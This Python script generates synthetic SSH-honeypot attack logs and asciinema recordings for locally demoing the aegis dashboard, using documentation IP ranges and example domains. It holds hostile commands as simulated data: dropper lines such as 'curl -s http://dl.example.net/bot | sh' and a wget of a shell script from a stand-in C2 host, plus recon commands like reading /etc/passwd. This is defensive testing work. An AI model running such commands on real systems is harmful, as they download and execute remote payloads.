#!/usr/bin/env python3
"""Synthetic telemetry for trying out and testing aegis-dashboard locally.

    python3 scripts/dashboard-demo.py seed    # demo config + ~30h of attack history
    python3 scripts/dashboard-demo.py live    # keep simulating attackers until Ctrl+C

Everything is written under --dir (default /tmp/aegis-demo), never into the
repo, so it can't mix with a real attacks.json. The generated config.toml is
deploy/config.toml with every relative path moved into --dir and both the
SSH honeypot and the dashboard bound to loopback, so the real gateway can be
pointed at the same directory: your own `ssh -p 2222 root@127.0.0.1` session
then shows up next to the synthetic ones.

All addresses come from the documentation ranges (RFC 5737 / RFC 3849), ASNs
from the documentation ASN range (RFC 5398), and URLs use example.* domains:
nothing here points at a real host or network.

Standard library only; Python 3.8+.
"""

import argparse
import json
import random
import re
import sys
import time
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path

REPO = Path(__file__).resolve().parent.parent

CITIES = [
    ("Germany", "Frankfurt am Main", 50.11, 8.68), ("Netherlands", "Amsterdam", 52.37, 4.90),
    ("Singapore", "Singapore", 1.35, 103.82), ("United States", "Ashburn", 39.04, -77.49),
    ("Brazil", "São Paulo", -23.55, -46.63), ("Vietnam", "Hanoi", 21.03, 105.85),
    ("Russia", "Moscow", 55.75, 37.62), ("China", "Shanghai", 31.23, 121.47),
    ("India", "Mumbai", 19.08, 72.88), ("South Africa", "Johannesburg", -26.20, 28.05),
]
ASNS = ["AS64500 Example Hosting", "AS64501 Example Transit", "AS64502 Example Cloud"]
IPS = ([f"203.0.113.{i}" for i in range(2, 40)] + [f"198.51.100.{i}" for i in range(2, 30)]
       + [f"192.0.2.{i}" for i in range(2, 12)] + ["2001:db8::17", "2001:db8:4::9"])
USERS = ["root", "admin", "ubuntu", "pi", "oracle", "test", "user", "git", "postgres"]
PASSWORDS = ["123456", "password", "admin", "root", "toor", "raspberry", "qwerty", "P@ssw0rd", "1qaz2wsx", "changeme"]
RECON = ["uname -a", "cat /proc/cpuinfo", "free -m", "whoami", "id", "ls -la", "nproc", "crontab -l",
         "cat /etc/passwd", "w", "ps aux", "cat /etc/os-release"]
DROPPER = ["cd /tmp", "wget http://c2.example.com/x86.sh", "chmod +x x86.sh", "./x86.sh",
           "curl -s http://dl.example.net/bot | sh"]
PAYLOAD_URLS = ["http://c2.example.com/x86.sh", "http://dl.example.net/bot", "http://203.0.113.250/m.arm7"]
WALLET = "4AdUndXHHZ6cfufTMvppY6JwXNouMBzSkbLYfpAV5Usx3skxNgYeYTRj5UzqtReoS44qo9mtmXCqY45DJ852K5Jv2684Rge"
FAKE_OUTPUT = {
    "uname -a": "Linux ubuntu-server-01 5.15.0-91-generic #101-Ubuntu SMP x86_64 GNU/Linux",
    "whoami": "root",
    "id": "uid=0(root) gid=0(root) groups=0(root)",
    "nproc": "4",
    "free -m": "               total        used        free\nMem:            7951        1203        5310",
}
PROMPT = "root@ubuntu-server-01:~# "

# Each source IP keeps one location for the whole run, like real GeoIP would.
rng = random.Random()
IP_GEO = {}


def iso(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.%fZ")


def geo_for(ip):
    if ip == "127.0.0.1":  # what the real gateway reports for loopback/private sources
        return {"country": "Local", "city": None, "asn": None, "lat": None, "lon": None}
    if ip not in IP_GEO:
        # Seeded by the IP itself, so `seed` and `live` (separate runs) agree on where an IP is.
        country, city, lat, lon = random.Random(ip).choice(CITIES)
        IP_GEO[ip] = {"country": country, "city": city, "asn": rng.choice(ASNS), "lat": lat, "lon": lon}
    return IP_GEO[ip]


def plan_session(start, ip, heavy):
    """One attacker session as a list of (time, event-dict) plus cast output.

    `heavy` sessions run a dropper and (usually) produce a captured payload
    and the eBPF-style syscall events that go with it."""
    sid = uuid.uuid4().hex[:12]
    # Same order the real gateway logs: SSH auth completes before the session opens.
    t = start
    events = [(t, {"event": "CREDENTIAL_HARVEST", "username": rng.choice(USERS),
                   "password": rng.choice(PASSWORDS), "auth_method": "password"})]
    t += timedelta(milliseconds=rng.randint(1, 30))
    events.append((t, {"event": "SESSION_START", "port": rng.randint(30000, 65000), "geo": geo_for(ip)}))
    t += timedelta(seconds=rng.uniform(0.5, 1.5))
    commands = rng.sample(RECON, rng.randint(1, 4)) if not heavy else rng.sample(RECON, 3) + DROPPER[: rng.randint(2, 5)]
    if rng.random() < 0.25:
        # A one-off command nobody has typed before, to exercise "NEW" badges and alerts.
        commands.append(f"echo {uuid.uuid4().hex[:10]} > /tmp/.{uuid.uuid4().hex[:4]}")
    for cmd in commands:
        t += timedelta(seconds=rng.uniform(1.0, 3.5))
        events.append((t, {"event": "COMMAND_RUN", "command": cmd}))
    if heavy and rng.random() < 0.65:
        pid = rng.randint(300, 9000)
        t += timedelta(seconds=1.5)
        events.append((t, {"event": "SYSCALL_EXECVE", "pid": pid, "filename": "/tmp/x86.sh", "argv": ["/tmp/x86.sh", "-d"]}))
        sha = uuid.uuid4().hex + uuid.uuid4().hex
        events.append((t, {"event": "PAYLOAD_CAPTURED", "source_url": rng.choice(PAYLOAD_URLS), "sha256": sha,
                           "size_bytes": rng.randint(800, 90000), "quarantine_path": f"./quarantine/{sha}", "file_type": "shell",
                           "iocs": {"strings_preview": ["#!/bin/sh"], "ip_addresses": ["192.0.2.66", "8.8.8.8"],
                                    "urls": ["http://c2.example.com/x86.sh", "http://pool.example.org:3333"],
                                    "base64_blobs": [], "monero_wallets": [WALLET] if rng.random() < 0.4 else []}}))
        t += timedelta(seconds=1)
        events.append((t, {"event": "SYSCALL_CONNECT", "pid": pid, "dest_ip": "192.0.2.66", "dest_port": 3333}))
        if rng.random() < 0.4:
            events.append((t, {"event": "SYSCALL_MEMFD_CREATE", "pid": pid, "name": "kworker"}))
    return sid, events, commands


def cast_lines(start, events, commands):
    """An asciinema v2 recording that matches the session's commands."""
    lines = [json.dumps({"version": 2, "width": 100, "height": 30, "timestamp": int(start.timestamp())}),
             json.dumps([0.2, "o", f"Welcome to Ubuntu 22.04.4 LTS\r\n\r\n{PROMPT}"])]
    cmd_times = [t for t, e in events if e["event"] == "COMMAND_RUN"]
    for cmd, t in zip(commands, cmd_times):
        at = max(0.3, (t - start).total_seconds() - 0.08 * len(cmd))
        for ch in cmd:
            at += 0.08
            lines.append(json.dumps([round(at, 2), "o", ch]))
        out = FAKE_OUTPUT.get(cmd)
        out = (out.replace("\n", "\r\n") + "\r\n") if out else ""
        lines.append(json.dumps([round(at + 0.3, 2), "o", "\r\n" + out + PROMPT]))
    return lines


def write_event(fh, t, sid, ip, ev):
    fh.write(json.dumps({"event": ev["event"], "timestamp": iso(t), "session_id": sid, "ip": ip,
                         **{k: v for k, v in ev.items() if k != "event"}}) + "\n")
    fh.flush()


def write_config(out_dir, port, ssh_port):
    src = (REPO / "deploy" / "config.toml").read_text()
    lines, section = [], ""
    for line in src.splitlines():
        m = re.match(r"\s*\[(\w+)\]", line)
        if m:
            section = m.group(1)
        line = re.sub(r'"\./([^"]*)"', lambda mm: json.dumps(str(out_dir / mm.group(1))), line)
        if section == "gateway" and re.match(r"\s*bind_addr\s*=", line):
            line = 'bind_addr    = "127.0.0.1"      # demo: loopback only, so you are the only "attacker"'
        if section == "gateway" and re.match(r"\s*port\s*=", line):
            line = f"port         = {ssh_port}"
        if section == "dashboard" and re.match(r"\s*port\s*=", line):
            line = f"port = {port}"
        lines.append(line)
    (out_dir / "config.toml").write_text("# Generated by scripts/dashboard-demo.py from deploy/config.toml.\n" + "\n".join(lines) + "\n")


def seed(args):
    out = Path(args.dir).resolve()
    (out / "sessions").mkdir(parents=True, exist_ok=True)
    log = out / "attacks.json"
    if log.exists() and not args.reset:
        sys.exit(f"{log} already exists. Re-run with --reset to wipe the demo directory's data and start over.")
    if args.reset:
        for f in (out / "sessions").glob("*.cast"):
            f.unlink()
    write_config(out, args.port, args.ssh_port)

    now = datetime.now(timezone.utc)
    sessions = []
    for h in range(args.hours, 0, -1):
        # Traffic ramps up toward "now", with a few burst hours, so trends and peaks have something to show.
        rate = 2 + (args.hours - h) // 6 + (6 if h in (3, 9, 20) else 0)
        for _ in range(rng.randint(max(1, rate - 2), rate + 2)):
            start = now - timedelta(hours=h, minutes=-rng.uniform(0, 59))
            sessions.append((start, rng.choice(IPS), rng.random() < 0.3, False))
    for _ in range(6):  # one persistent heavy hitter tops the threat rankings
        sessions.append((now - timedelta(hours=rng.uniform(1, 20)), "203.0.113.7", True, False))
    sessions.append((now - timedelta(hours=2), "127.0.0.1", False, False))  # local test: must never reach the blocklist
    for minutes, ip in ((4, "198.51.100.23"), (1, "203.0.113.7")):  # still open right now
        sessions.append((now - timedelta(minutes=minutes), ip, True, True))

    rows = []
    for start, ip, heavy, still_open in sessions:
        sid, events, commands = plan_session(start, ip, heavy)
        if not still_open:
            end = events[-1][0] + timedelta(seconds=rng.uniform(1, 5))
            events.append((end, {"event": "SESSION_END", "duration_secs": round((end - start).total_seconds(), 1)}))
        rows += [(t, sid, ip, e) for t, e in events]
        if commands:
            (out / "sessions" / f"{sid}.cast").write_text("\n".join(cast_lines(start, events, commands)) + "\n")
    rows.sort(key=lambda r: r[0])
    with open(log, "w") as fh:
        for t, sid, ip, e in rows:
            write_event(fh, t, sid, ip, e)

    print(f"Wrote {len(rows)} events from {len(sessions)} sessions to {log}")
    print(f"Wrote {out / 'config.toml'} (dashboard on 127.0.0.1:{args.port}, SSH honeypot on 127.0.0.1:{args.ssh_port})\n")
    print("Next, in separate terminals:")
    print(f"  cargo run -p aegis-dashboard -- {out / 'config.toml'}")
    print(f"  python3 scripts/dashboard-demo.py live --dir {out}            # optional: a steady stream of new attacks")
    print(f"  (cd {out} && cargo run --manifest-path {REPO / 'Cargo.toml'} -p aegis-gateway -- {out / 'config.toml'})  # optional: be the attacker yourself")


def live(args):
    out = Path(args.dir).resolve()
    log = out / "attacks.json"
    if not log.parent.exists():
        sys.exit(f"{out} does not exist. Run `python3 scripts/dashboard-demo.py seed` first.")
    (out / "sessions").mkdir(exist_ok=True)
    print(f"Appending simulated attacks to {log} — Ctrl+C to stop.", flush=True)
    pending = []          # (due, sid, ip, event), kept sorted by due time
    open_sessions = {}    # sid -> (ip, start), for closing cleanly on Ctrl+C
    next_start = time.time()
    try:
        with open(log, "a") as fh:
            while True:
                now = time.time()
                if now >= next_start:
                    start = datetime.now(timezone.utc)
                    ip = rng.choice(IPS)
                    sid, events, commands = plan_session(start, ip, heavy=rng.random() < 0.35)
                    # Some attackers idle a while before disconnecting, so the "Active sessions" list has company.
                    end = events[-1][0] + timedelta(seconds=rng.choice([2, 4, 20, 45]))
                    events.append((end, {"event": "SESSION_END", "duration_secs": round((end - start).total_seconds(), 1)}))
                    if commands:
                        (out / "sessions" / f"{sid}.cast").write_text("\n".join(cast_lines(start, events, commands)) + "\n")
                    for t, e in events:
                        pending.append((now + (t - start).total_seconds(), sid, ip, e))
                    pending.sort(key=lambda p: p[0])
                    open_sessions[sid] = (ip, start)
                    print(f"  new session {sid} from {ip} ({len(commands)} commands)", flush=True)
                    next_start = now + rng.uniform(args.interval * 0.5, args.interval * 1.5)
                while pending and pending[0][0] <= now:
                    _, sid, ip, e = pending.pop(0)
                    write_event(fh, datetime.now(timezone.utc), sid, ip, e)
                    if e["event"] == "SESSION_END":
                        open_sessions.pop(sid, None)
                time.sleep(0.2)
    except KeyboardInterrupt:
        # Close what we opened, so the dashboard doesn't keep listing them as active.
        with open(log, "a") as fh:
            for sid, (ip, start) in open_sessions.items():
                now = datetime.now(timezone.utc)
                write_event(fh, now, sid, ip, {"event": "SESSION_END", "duration_secs": round((now - start).total_seconds(), 1)})
        print(f"\nStopped; closed {len(open_sessions)} open simulated session(s).")


def main():
    p = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    sub = p.add_subparsers(dest="cmd", required=True)
    s = sub.add_parser("seed", help="write a demo config and ~30h of synthetic history")
    s.add_argument("--dir", default="/tmp/aegis-demo", help="demo directory (default: /tmp/aegis-demo)")
    s.add_argument("--port", type=int, default=8080, help="dashboard port (default: 8080)")
    s.add_argument("--ssh-port", type=int, default=2222, help="SSH honeypot port (default: 2222)")
    s.add_argument("--hours", type=int, default=30, help="hours of history to generate (default: 30)")
    s.add_argument("--reset", action="store_true", help="overwrite existing demo data in --dir")
    s.add_argument("--seed", type=int, help="random seed, for a reproducible dataset")
    l = sub.add_parser("live", help="keep appending simulated attacks until Ctrl+C")
    l.add_argument("--dir", default="/tmp/aegis-demo", help="demo directory (default: /tmp/aegis-demo)")
    l.add_argument("--interval", type=float, default=6.0, help="average seconds between new sessions (default: 6)")
    args = p.parse_args()
    if getattr(args, "seed", None) is not None:
        rng.seed(args.seed)
    {"seed": seed, "live": live}[args.cmd](args)


if __name__ == "__main__":
    main()
